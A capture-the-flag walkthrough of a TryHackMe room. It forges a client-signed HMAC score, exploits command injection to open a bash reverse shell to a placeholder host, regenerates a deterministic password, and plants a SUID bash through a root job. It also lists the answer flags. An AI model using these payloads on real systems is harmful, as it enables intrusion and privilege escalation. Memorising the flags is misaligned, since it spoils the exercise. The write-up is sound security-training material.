# TryHackMe — SQ1: The Unwinnable Game

> The first room of TryHackMe's Sidequests 2026, set in Cypher Creek. A ransom portal says the town gets its files back if someone beats the Yeti's game, but the game is built so nobody can. The score check is signed in the browser with an HMAC key shipped in the JavaScript, so a forged win opens the vault. The vault's file-recovery form passes its input to a shell script (command injection as `relay`). A deterministic password generator in `/opt` gives the `operator` account. A root "maintenance runner" executes whatever operator drops in a folder, which gives root.

## Recon

Recon ran with my own tool, [soul-toolkit](https://github.com/Soulsagate/soul-toolkit) (`toolkit recon <target-ip> --room "SQ1 The Unwinnable Game"`).

| Port | Service |
|---|---|
| 22/tcp | OpenSSH 9.6p1 (Ubuntu), public-key only |
| 31337/tcp | Werkzeug 3.1.9 / Python 3.12, "Cypher Creek Ransom Portal" |

Content discovery found only `/vault`, which redirects to `/` until you've won.

## Flag 1: forging a winning score

The page loads `/static/sha256.js` and `/static/game.js`. Each round of the game gives you less time, `max(1000 * 0.75^(round-1), 10)` ms, so winning by playing is impossible. But the score submission is signed in the browser:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";
...
const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
await fetch("/api/score", { method: "POST", body: JSON.stringify({ score: finalScore, sig }) });
```

The server's only check is that the HMAC matches, and the key is public. The response carries `ok` (valid signature) and `won`. Forging signatures for round numbers until `won` comes back true:

```python
import hmac, hashlib, requests
T = "http://<target-ip>:31337"; K = b"yeti-loves-round-numbers"
s = requests.Session(); s.get(T + "/")
for n in [10, 50, 100, 500, 1000]:
    sig = hmac.new(K, str(n).encode(), hashlib.sha256).hexdigest()
    d = s.post(T + "/api/score", json={"score": n, "sig": sig}).json()
    print(n, d)
    if d.get("won"): break
print(s.get(T + "/vault").text)
```

`10` returns `{"ok":true,"won":false}`, and `50` returns `{"message":"That's... not supposed to happen.","ok":true,"won":true}`. The Flask session cookie now has `won: true`, and `/vault` shows **flag 1**.

## Flag 2: command injection in the recovery form

The vault has a "Name a household" form. `vault.js` posts it as `household=<name>` (form-encoded) to `/api/recover` and prints the JSON `output`, which is the log of a shell script:

```
[recover] searching the Cypher Stream for 'creekside_inn'...
[recover] found creekside_inn.enc (349 bytes)
[recover] decrypting bundle from the stream...
```

Classic separators all work:

| Payload | Result |
|---|---|
| `creekside_inn;id` | normal output, then `uid=1001(relay)` |
| `creekside_inn\|id`, `&&id`, newline + `id` | `uid=1001(relay)` |
| `creekside_inn$(id)` | substituted into the name, so it also runs |
| `../../../../etc/passwd`, `{{7*7}}` | no bundle (no traversal, no SSTI) |

A reverse shell over it:

```bash
curl -s --max-time 5 -b "session=<won-cookie>" \
  --data-urlencode "household=x;bash -c 'bash -i >& /dev/tcp/<my-ip>/4444 0>&1'" \
  http://<target-ip>:31337/api/recover
```

`~/user.txt` holds **flag 2**.

## Flag 3: the key generator in /opt

relay's `.bash_history` shows someone using `/opt/cypher-stream`. They ran `keygen.py` and then `su operator`. That directory belongs to relay and has:

- `flag_enum.txt` with **flag 3**;
- `recover.sh`, the script behind the web form;
- `queue/*.enc`, the household bundles;
- `keygen.py`;
- `relay-maintenance-runner.py`, owned by root and running as root (`ps` shows it as PID 604).

## Flag 4: the same recipe, every time

`keygen.py` explains in its own comments how operator's password is built:

```python
ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

"Deterministic, no state to lose, no secret to leak" means anyone who can read the script and knows the hostname can regenerate the password. Running it prints a 16-hex-character password. SSH only accepts keys, so `su` from the relay shell (already a PTY) is the way in:

```bash
python3 /opt/cypher-stream/keygen.py
su operator
cat ~/*.txt
```

That gives **flag 4**.

## Flag 5: who really runs the relay

`relay-maintenance-runner.py` loops as root:

```python
TASKS_DIR = "/home/operator/maintenance"
...
if not stat.S_ISREG(st.st_mode): continue
if st.st_uid != OPERATOR_UID:    continue
subprocess.run(["/bin/bash", path], timeout=10)
os.remove(path)
```

"The operator account is not trusted with sudo", but it can still have root run any shell script it writes. This leaves a SUID bash:

```bash
mkdir -p ~/maintenance
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n' > ~/maintenance/fix.sh
sleep 10
/tmp/rootbash -p -c 'id; cat /root/root.txt'
# uid=1002(operator) ... euid=0(root)
```

`/root/root.txt` is **flag 5**. `/root/callback.conf` shows who's really behind the relay:

```
uplink_host = relay.mt-ransommit.summit
uplink_port = 9443
operator    = the_bandit_yeti
note        = "the town pays the toll or the town stays dark"
```

Cleanup: `/tmp/rootbash -p -c 'rm -f /tmp/rootbash'`. A plain `rm` fails because `/tmp` has the sticky bit and the file belongs to root.

## Answers

| Flag | Where | Value |
|---|---|---|
| 1 | `/vault` after a forged win | `THM{never_trust_a_client_side_scoreboard}` |
| 2 | `/home/relay/user.txt` | `THM{the_stream_gives_up_its_files}` |
| 3 | `/opt/cypher-stream/flag_enum.txt` | `THM{the_key_was_hiding_in_the_comments}` |
| 4 | operator's home | `THM{same_recipe_every_time}` |
| 5 | `/root/root.txt` | `THM{the_yeti_trusted_too_soon}` |

The relay's real operator, according to `callback.conf`, is `the_bandit_yeti`.

## Takeaways

- **A secret shipped to the client isn't a secret.** HMAC signing only proves integrity if the attacker doesn't have the key. A score check has to be calculated on the server, from game state the server tracks.
- **Never pass user input to a shell.** `recover.sh` used the household name inside a command. The fix is a strict allowlist (`^[a-z_]+$`) and `subprocess.run([...])` with no shell.
- **"Deterministic" plus "readable" means "public".** A password made from the hostname and a salt stored in the same script has no secret in it at all.
- **A root job that executes files from a lower-privileged user's folder is sudo with extra steps.** The owner check only made sure the file was written by operator, which is exactly the user it should have protected against.
